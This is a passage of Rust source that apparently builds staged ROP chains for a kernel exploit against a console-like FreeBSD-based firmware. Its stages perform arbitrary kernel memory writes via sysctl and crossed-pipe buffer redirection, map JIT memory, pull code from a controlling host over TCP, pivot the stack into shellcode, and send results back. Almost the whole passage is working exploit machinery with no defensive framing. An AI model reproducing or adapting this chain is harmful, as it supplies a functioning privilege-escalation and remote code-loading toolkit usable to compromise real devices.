        r.set(na_slot, r.addr(name_a_off));
        r.set(nb_slot, r.addr(name_b_off));
        r.set(va_slot, r.addr(val_lo_off));
        r.set(vw_slot, r.addr(val_wr_off));
        r.build(false)
    }

    pub fn stage_kwrite32_batch(&self, writes: &[(u64, u32)]) -> Vec<u8> {
        info!(count = writes.len(), "Stage: kwrite32_batch");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:KWRITE");
        let s = self.scratch;
        let mut na_slots = Vec::new();
        let mut nb_slots = Vec::new();
        let mut va_slots = Vec::new();
        let mut vw_slots = Vec::new();

        for _ in writes {
            r.align();
            r.set_r8(4);
            let na_slot = r.pos() + 8;
            r.pop_rdi(0);
            r.pop_rdx(0);
            r.pop_rsi(0);
            let va_slot = r.pos() + 8;
            r.pop_rcx(0);
            r.call_lk(self.fw.lk.sysctlbyname);
            na_slots.push(na_slot);
            va_slots.push(va_slot);

            r.align();
            r.set_r8(4);
            let nb_slot = r.pos() + 8;
            r.pop_rdi(0);
            r.pop_rdx(0);
            r.pop_rsi(0);
            let vw_slot = r.pos() + 8;
            r.pop_rcx(0);
            r.call_lk(self.fw.lk.sysctlbyname);
            nb_slots.push(nb_slot);
            vw_slots.push(vw_slot);
        }

        r.pop_rax(1);
        r.pop_rdi(s + 0x1F20);
        r.store();
        let buf_slot = r.tcp_send(1);
        r.set(buf_slot, s + 0x1F20);
        r.sleep(5000);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );

        let name_a_off = r.place(b"kern.smp.cpus\0");
        let name_b_off = r.place(b"kern.smp.maxcpus\0");
        for (i, &(addr, value)) in writes.iter().enumerate() {
            let val_lo_off = r.place(&(addr as u32).to_le_bytes());
            let val_wr_off = r.place(&value.to_le_bytes());
            r.set(na_slots[i], r.addr(name_a_off));
            r.set(nb_slots[i], r.addr(name_b_off));
            r.set(va_slots[i], r.addr(val_lo_off));
            r.set(vw_slots[i], r.addr(val_wr_off));
        }
        r.build(false)
    }

    pub fn stage_kwrite32_oidc(&self, value: u32) -> Vec<u8> {
        debug!(value = format_args!("0x{value:x}"), "Stage: kwrite32_oidc");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:KWRITE");
        let s = self.scratch;

        r.align();
        r.set_r8(4);
        let nc_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(0);
        r.pop_rsi(0);
        let vc_slot = r.pos() + 8;
        r.pop_rcx(0);
        r.call_lk(self.fw.lk.sysctlbyname);

        r.pop_rax(1);
        r.pop_rdi(s + 0x1F20);
        r.store();
        let buf_slot = r.tcp_send(1);
        r.set(buf_slot, s + 0x1F20);
        r.sleep(5000);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );

        let name_c_off = r.place(b"p1003_1b.priority_scheduling\0");
        let val_off = r.place(&value.to_le_bytes());
        r.set(nc_slot, r.addr(name_c_off));
        r.set(vc_slot, r.addr(val_off));
        r.build(false)
    }

    // ── Payload stages ──

    pub fn stage_jitshm_create(&self, size: u64) -> Vec<u8> {
        info!(size, "Stage: jitshm_create");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:JITSHM");
        let s = self.scratch;
        let result = s + 0x1E00;
        let name_buf = s + 0x1D00;
        let clean_syscall = self.lk + self.fw.lk.clean_syscall;

        r.pop_rax(0);
        r.pop_rdi(name_buf);
        r.store();

        r.align();
        r.pop_rax(0x215);
        r.pop_rdi(name_buf);
        r.pop_rdx(7);
        r.pop_rsi(size);
        r.pop_rcx(0);
        r.qw(clean_syscall);
        r.pop_rdi(result);
        r.store();

        let buf_slot = r.tcp_send(8);
        r.set(buf_slot, result);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        r.build(false)
    }

    pub fn stage_mmap_fd(&self, size: u64, fd: u64, prot: u64, flags: u64) -> Vec<u8> {
        info!(size, fd, "Stage: mmap_fd");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:MMAP_F");
        let s = self.scratch;
        let result = s + 0x1E00;

        r.align();
        r.set_r8(fd);
        r.pop_rdi(0);
        r.pop_rdx(prot);
        r.pop_rsi(size);
        r.pop_rcx(flags);
        r.call_lk(self.fw.lk.mmap);
        r.pop_rdi(result);
        r.store();

        let buf_slot = r.tcp_send(8);
        r.set(buf_slot, result);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        r.build(false)
    }

    pub fn stage_recv_into(&self, dest_addr: u64, size: u64) -> Vec<u8> {
        info!(
            dest = format_args!("0x{dest_addr:x}"),
            size, "Stage: recv_into"
        );
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:RECV_I");
        let s = self.scratch;
        let clean_syscall = self.lk + self.fw.lk.clean_syscall;

        r.align();
        let mcpy_dst = r.pos() + 8;
        r.pop_rdi(0);
        r.pop_rdx(8);
        r.pop_rsi(self.conn_fd_loc);
        r.call_n(self.fw.sn.plt_memcpy);

        // Signal ready before recv — host waits for this instead of sleeping
        let ready_slot = r.tcp_send(4);
        r.set(ready_slot, s + 0x1F00);

        r.align();
        r.set_r8(0);
        r.pop_rax(0x1D); // recvfrom
        let recv_fd = r.target();
        r.pop_rdi(0);
        r.pop_rdx(size);
        r.pop_rsi(dest_addr);
        r.pop_rcx(0x40); // MSG_WAITALL
        r.qw(clean_syscall);
        r.pop_rdi(s + 0x1F20);
        r.store();
        r.set(mcpy_dst, r.addr(recv_fd));

        let buf_slot = r.tcp_send(4);
        r.set(buf_slot, s + 0x1F20);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        r.build(false)
    }

    pub fn stage_call_shellcode(
        &self,
        entry: u64,
        args_addr: u64,
        result_offset: u64,
        result_size: u64,
        stack_top: u64,
    ) -> Vec<u8> {
        info!(entry = format_args!("0x{entry:x}"), "Stage: call_shellcode");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:CALL_S");
        let lc_pop_rdi = self.lc + self.fw.lc.pop_rdi;
        let lc_pivot = self.lc + self.fw.lc.pivot;
        let lc_store = self.lc + self.fw.lc.store;
        let s = self.scratch;
        let result_addr = s + 0x1F00;
        let pivot_fwd = s + 0x1C00;
        let pivot_ret = s + 0x1C40;
        let nst_raw = if stack_top != 0 {
            stack_top - 0x100
        } else {
            s + 0x1B00
        };
        let nst = (nst_raw & !0xF) | 8;

        r.pop_rax(args_addr);
        r.pop_rdi(nst);
        r.store();
        r.pop_rax(entry);
        r.pop_rdi(nst + 0x08);
        r.store();
        r.pop_rax(lc_pop_rdi);
        r.pop_rdi(nst + 0x10);
        r.store();
        r.pop_rax(pivot_ret);
        r.pop_rdi(nst + 0x18);
        r.store();
        r.pop_rax(lc_pivot);
        r.pop_rdi(nst + 0x20);
        r.store();

        r.pop_rax(nst);
        r.pop_rdi(pivot_fwd + 0x38);
        r.store();

        let cont_slot = r.pos() + 8;
        r.pop_rax(0);
        r.pop_rdi(pivot_ret + 0x38);
        r.store();

        r.align();
        r.pop_rdi(pivot_fwd);
        r.pivot();

        let chain_cont = r.pos();
        r.qw(result_addr);
        r.qw(lc_store);

        let buf_slot = r.tcp_send(result_size);
        r.set(buf_slot, args_addr + result_offset);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );

        r.set(cont_slot, r.addr(chain_cont));
        r.build(false)
    }

    pub fn stage_done(&self, msg: &str, halt: bool) -> Vec<u8> {
        info!(msg, halt, "Stage: done");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:DONE__");
        let s = self.scratch;
        let load = self.load_addr();

        r.align();
        let m0 = r.pos() + 8;
        r.pop_rdi(0);
        r.call_n(self.fw.sn.sendnotif);

        r.pop_rax(0x444F4E45); // 'DONE'
        r.pop_rdi(s + 0x1F00);
        r.store();
        let buf_slot = r.tcp_send(4);
        r.set(buf_slot, s + 0x1F00);

        r.pop_rdi(self.conn_fd_loc);
        r.qw(load);
        let close_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.store();
        r.align();
        r.set(close_slot, r.addr(r.pos() + 8));
        r.pop_rdi(0);
        r.call_lk(self.fw.lk.close);

        r.repair_net_state();

        if halt {
            r.halt();
        } else {
            r.exit_thread();
        }

        let msg_off = r.place(&[msg.as_bytes(), b"\0"].concat());
        r.set(m0, r.addr(msg_off));
        r.build(false)
    }

    pub fn stage_diag(&self, test_name: &str) -> Vec<u8> {
        info!(test = test_name, "Stage: diag");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:DIAG__");
        let s = self.scratch;
        let result_buf = s + 0x1F00;
        let load = self.load_addr();
        r.phase0();

        r.nop();
        let diag_msg_slot = r.pos() + 8;
        r.pop_rdi(0);
        r.call_n(self.fw.sn.sendnotif);

        match test_name {
            "ping" => {
                r.pop_rax(0xDEAD0001);
                r.pop_rdi(result_buf);
                r.store();
                r.pop_rax(0xCAFE0001);
                r.pop_rdi(result_buf + 4);
                r.store();
            }
            "socketpair" => {
                let pair_addr = s + 0x100;
                r.align();
                r.pop_rdi(AF_UNIX as u64);
                r.pop_rdx(0);
                r.pop_rsi(SOCK_STREAM as u64);
                r.pop_rcx(pair_addr);
                r.call_lk(self.fw.lk.socketpair);
                r.pop_rdi(result_buf);
                r.store();
                r.pop_rdi(pair_addr);
                r.qw(load);
                r.pop_rdi(result_buf + 4);
                r.store();
            }
            "aio_submit" => {
                let pair_addr = s + 0x100;
                let req_buf = s + 0x200;
                let sink_buf = s + 0x300;
                let id_out = s + 0x400;
                r.align();
                r.pop_rdi(AF_UNIX as u64);
                r.pop_rdx(0);
                r.pop_rsi(SOCK_STREAM as u64);
                r.pop_rcx(pair_addr);
                r.call_lk(self.fw.lk.socketpair);
                r.pop_rax(0);
                r.pop_rdi(req_buf);
                r.store();
                r.pop_rax(1);
                r.pop_rdi(req_buf + 0x08);
                r.store();
                r.pop_rax(sink_buf);
                r.pop_rdi(req_buf + 0x10);
                r.store();
                r.pop_rax(0);
                r.pop_rdi(req_buf + 0x18);
                r.store();
                r.pop_rdi(pair_addr);
                r.qw(load);
                r.pop_rdi(req_buf + 0x20);
                r.store();
                r.align();
                r.pop_rdi(req_buf);
                r.pop_rdx(3);
                r.pop_rsi(1);
                r.pop_rcx(id_out);
                r.call_lk(self.fw.lk.aio_submit_read);
                r.pop_rdi(result_buf);
                r.store();
                r.pop_rdi(id_out);
                r.qw(load);
                r.pop_rdi(result_buf + 4);
                r.store();
            }
            "aio_poll" => {
                let pair_addr = s + 0x100;
                let req_buf = s + 0x200;
                let sink_buf = s + 0x300;
                let id_out = s + 0x400;
                let states_buf_local = s + 0x410;
                r.align();
                r.pop_rdi(AF_UNIX as u64);
                r.pop_rdx(0);
                r.pop_rsi(SOCK_STREAM as u64);
                r.pop_rcx(pair_addr);
                r.call_lk(self.fw.lk.socketpair);
                r.pop_rax(0);
                r.pop_rdi(req_buf);
                r.store();
                r.pop_rax(1);
                r.pop_rdi(req_buf + 0x08);
                r.store();
                r.pop_rax(sink_buf);
                r.pop_rdi(req_buf + 0x10);
                r.store();
                r.pop_rax(0);
                r.pop_rdi(req_buf + 0x18);
                r.store();
                r.pop_rdi(pair_addr);
                r.qw(load);
                r.pop_rdi(req_buf + 0x20);
                r.store();
                r.align();
                r.pop_rdi(req_buf);
                r.pop_rdx(3);
                r.pop_rsi(1);
                r.pop_rcx(id_out);
                r.call_lk(self.fw.lk.aio_submit_read);
                r.sleep(200000);
                r.align();
                r.pop_rdi(id_out);
                r.pop_rdx(states_buf_local);
                r.pop_rsi(1);
                r.call_lk(self.fw.lk.aio_multi_poll.unwrap());
                r.pop_rdi(states_buf_local);
                r.qw(load);
                r.pop_rdi(result_buf);
                r.store();
                r.pop_rdi(id_out);
                r.qw(load);
                r.pop_rdi(result_buf + 4);
                r.store();
            }
            "setup_mini" => {
                let n = 2usize;
                for i in 0..n {
                    self.emit_socketpair_aio(
                        &mut r,
                        s + 0x100 + (i * 8) as u64,
                        s + 0x200,
                        s + 0x300,
                        s + 0x400 + (i * 4) as u64,
                    );
                }
                r.sleep(200000);
                r.align();
                r.pop_rdi(s + 0x400);
                r.pop_rdx(s + 0x410);
                r.pop_rsi(n as u64);
                r.call_lk(self.fw.lk.aio_multi_poll.unwrap());
                r.pop_rdi(s + 0x410);
                r.qw(load);
                r.pop_rdi(result_buf);
                r.store();
                r.pop_rdi(s + 0x400);
                r.qw(load);
                r.pop_rdi(result_buf + 4);
                r.store();
            }
            "getpid" => {
                r.call_lk(self.fw.lk.getpid);
                r.pop_rdi(result_buf + 4);
                r.store();
                r.pop_rax(0);
                r.pop_rdi(result_buf);
                r.store();
            }
            _ => {
                r.pop_rax(0xBAD00000);
                r.pop_rdi(result_buf);
                r.store();
                r.pop_rax(0);
                r.pop_rdi(result_buf + 4);
                r.store();
            }
        }

        let buf_slot = r.tcp_send(8);
        r.set(buf_slot, result_buf);
        r.sleep(100000);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        let diag_msg_off = r.place(&format!("DIAG:{test_name}\0").into_bytes());
        r.set(diag_msg_slot, r.addr(diag_msg_off));
        r.build(false)
    }

    pub fn stage_aio_cleanup(&self, ids_data: &[u8], count: usize) -> Vec<u8> {
        info!(count, "Stage: aio_cleanup");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:AIO_CL");
        let s = self.scratch;
        let ids_addr = s + 0x1200;
        let states_buf = s + 0x1400;
        let result = s + 0x1F00;

        for i in 0..count {
            let gid = u32::from_le_bytes(ids_data[i * 4..(i + 1) * 4].try_into().unwrap());
            r.pop_rax(gid as u64);
            r.pop_rdi(ids_addr + (i * 4) as u64);
            r.store();
        }

        r.align();
        r.pop_rdi(ids_addr);
        r.pop_rdx(states_buf);
        r.pop_rsi(count as u64);
        r.call_lk(self.fw.lk.aio_multi_cancel.unwrap());
        r.pop_rdi(result);
        r.store();
        r.pop_rax(0);
        r.pop_rdi(result + 4);
        r.store();

        let buf_slot = r.tcp_send(8);
        r.set(buf_slot, result);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        r.build(false)
    }

    pub fn stage_close_fds(&self, fds: &[u64]) -> Vec<u8> {
        info!(count = fds.len(), "Stage: close_fds");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:CLOSE_");
        let s = self.scratch;
        let result = s + 0x1F00;

        for &fd in fds {
            r.align();
            r.pop_rdi(fd);
            r.call_lk(self.fw.lk.close);
        }

        r.pop_rax(fds.len() as u64);
        r.pop_rdi(result);
        r.store();
        let buf_slot = r.tcp_send(4);
        r.set(buf_slot, result);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        r.build(false)
    }

    /// Create two pipe pairs via pipe2() and send back the 4 fds (16 bytes).
    pub fn stage_pipe2_x2(&self) -> Vec<u8> {
        info!("Stage: pipe2_x2");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:PIPE2X");
        let pipe_buf = self.scratch + 0x1D00;

        // pipe2(&pipe_buf[0], 0) — master pair
        r.align();
        r.pop_rdi(pipe_buf);
        r.pop_rsi(0);
        r.call_lk(self.fw.lk.pipe2);

        // pipe2(&pipe_buf[8], 0) — victim pair
        r.align();
        r.pop_rdi(pipe_buf + 8);
        r.pop_rsi(0);
        r.call_lk(self.fw.lk.pipe2);

        // Send 16 bytes: [master_rd, master_wr, victim_rd, victim_wr]
        let bs = r.tcp_send(16);
        r.set(bs, pipe_buf);
        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        r.build(false)
    }

    /// Write kernel values via crossed pipe R/W, optionally verify.
    ///
    /// For each (addr, val): builds a pipebuf struct pointing at addr,
    /// flushes it through the master pipe to redirect the victim pipe's
    /// buffer, then writes the value through the victim pipe.
    ///
    /// pipe_fds: [master_rd, master_wr, victim_rd, victim_wr]
    /// If verify_addr != 0, reads 8 bytes from it after all writes
    /// and sends back (8B). Otherwise sends 4B zero ack.
    pub fn stage_pipe_kw32_batch(
        &self,
        writes: &[(u64, u32)],
        pipe_fds: [i32; 4],
        verify_addr: u64,
    ) -> Vec<u8> {
        info!(count = writes.len(), "Stage: pipe_kw32_batch");
        let mut r = self.new_rop();
        self.diag_marker(&mut r, b"S:PKW32B");
        let pipebuf = self.scratch + 0x1A00; // 24 bytes for pipebuf struct
        let valslot = self.scratch + 0x1A18; // 4-8 bytes for the write/read value

        let mrd = pipe_fds[0] as u64;
        let mwr = pipe_fds[1] as u64;
        let _vrd = pipe_fds[2] as u64;
        let vwr = pipe_fds[3] as u64;

        for &(addr, val) in writes {
            // Build pipebuf: {cnt=4, in=0, out=0, size=0x4000, buffer=addr}
            r.pop_rax(4);
            r.pop_rdi(pipebuf);
            r.store(); // cnt = 4
            r.pop_rax(0);
            r.pop_rdi(pipebuf + 4);
            r.store(); // in = 0
            r.pop_rdi(pipebuf + 8);
            r.store(); // out = 0
            r.pop_rax(0x4000);
            r.pop_rdi(pipebuf + 12);
            r.store(); // size = 0x4000
            r.pop_rax(addr & 0xFFFFFFFF);
            r.pop_rdi(pipebuf + 16);
            r.store(); // buffer lo
            r.pop_rax((addr >> 32) & 0xFFFFFFFF);
            r.pop_rdi(pipebuf + 20);
            r.store(); // buffer hi

            // flush: write(master_wr, pipebuf, 24)
            r.align();
            r.set_args(mwr, pipebuf, 24, None);
            r.call_lk(self.fw.lk.write);

            // flush: read(master_rd, pipebuf, 24)
            r.align();
            r.set_args(mrd, pipebuf, 24, None);
            r.call_lk(self.fw.lk.read);

            // Store value, write(victim_wr, &value, 4)
            r.pop_rax(val as u64);
            r.pop_rdi(valslot);
            r.store();
            r.align();
            r.set_args(vwr, valslot, 4, None);
            r.call_lk(self.fw.lk.write);
        }

        if verify_addr != 0 {
            let vrd = pipe_fds[2] as u64;

            // Build pipebuf for 8-byte read from verify_addr
            r.pop_rax(8);
            r.pop_rdi(pipebuf);
            r.store();
            r.pop_rax(0);
            r.pop_rdi(pipebuf + 4);
            r.store();
            r.pop_rdi(pipebuf + 8);
            r.store();
            r.pop_rax(0x4000);
            r.pop_rdi(pipebuf + 12);
            r.store();
            r.pop_rax(verify_addr & 0xFFFFFFFF);
            r.pop_rdi(pipebuf + 16);
            r.store();
            r.pop_rax((verify_addr >> 32) & 0xFFFFFFFF);
            r.pop_rdi(pipebuf + 20);
            r.store();

            // flush
            r.align();
            r.set_args(mwr, pipebuf, 24, None);
            r.call_lk(self.fw.lk.write);
            r.align();
            r.set_args(mrd, pipebuf, 24, None);
            r.call_lk(self.fw.lk.read);

            // read 8 bytes from victim_rd
            r.align();
            r.set_args(vrd, valslot, 8, None);
            r.call_lk(self.fw.lk.read);

            let buf_slot = r.tcp_send(8);
            r.set(buf_slot, valslot);
        } else {
            // Send 4-byte zero ack
            r.pop_rax(0);
            r.pop_rdi(valslot);
            r.store();
            let buf_slot = r.tcp_send(4);
            r.set(buf_slot, valslot);
        }

        r.reload_loop(
            self.reload_dest(),
            self.reload_size,
            Some(self.conn_fd_loc),
            None,
        );
        r.build(false)
    }
}
